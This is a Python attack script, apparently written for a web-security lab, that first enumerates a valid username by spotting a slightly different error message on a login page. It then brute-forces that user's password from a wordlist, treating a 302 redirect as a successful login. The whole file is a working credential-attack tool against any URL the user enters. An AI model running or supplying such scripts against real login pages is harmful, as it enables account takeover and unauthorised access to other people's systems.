import requests


if __name__ == "__main__":
    target_url_input=input("Enter the target url:")

clean_url = target_url_input.strip().rstrip("/")
TARGET_URL = clean_url if clean_url.endswith("/login") else f"{clean_url}/login"


with open("wordlists/usernames.txt") as f:
    usernames = [line.strip() for line in f if line.strip()]

with open("wordlists/passwords.txt") as f:
    passwords = [line.strip() for line in f if line.strip()]

# --- Enumerate Valid Username ---
print("[*] Phase 1: Enumerating username...")
valid_user = None

for user in usernames:
    resp = requests.post(TARGET_URL, data={"username": user, "password": "wrongpassword123"})
    # Look for the subtle typo (trailing space instead of a period)
    if "Invalid username or password." not in resp.text:
        valid_user = user
        print(f"[+] Found valid username: {valid_user!r} (Length: {len(resp.text)})")
        break

if not valid_user:
    print("[-] No valid username found. Check your TARGET_URL or usernames.txt.")
    exit()

# --- Brute-Force Password ---
print(f"\n[*] Phase 2: Brute-forcing password for '{valid_user}'...")
session = requests.Session()

for pwd in passwords:
    # allow_redirects=False lets catch the 302 redirect on a successful login immediately
    resp = session.post(
        TARGET_URL,
        data={"username": valid_user, "password": pwd},
        allow_redirects=False,
    )
    if resp.status_code == 302:
        print(f"[+] SUCCESS! Credentials -> {valid_user}:{pwd}")
        break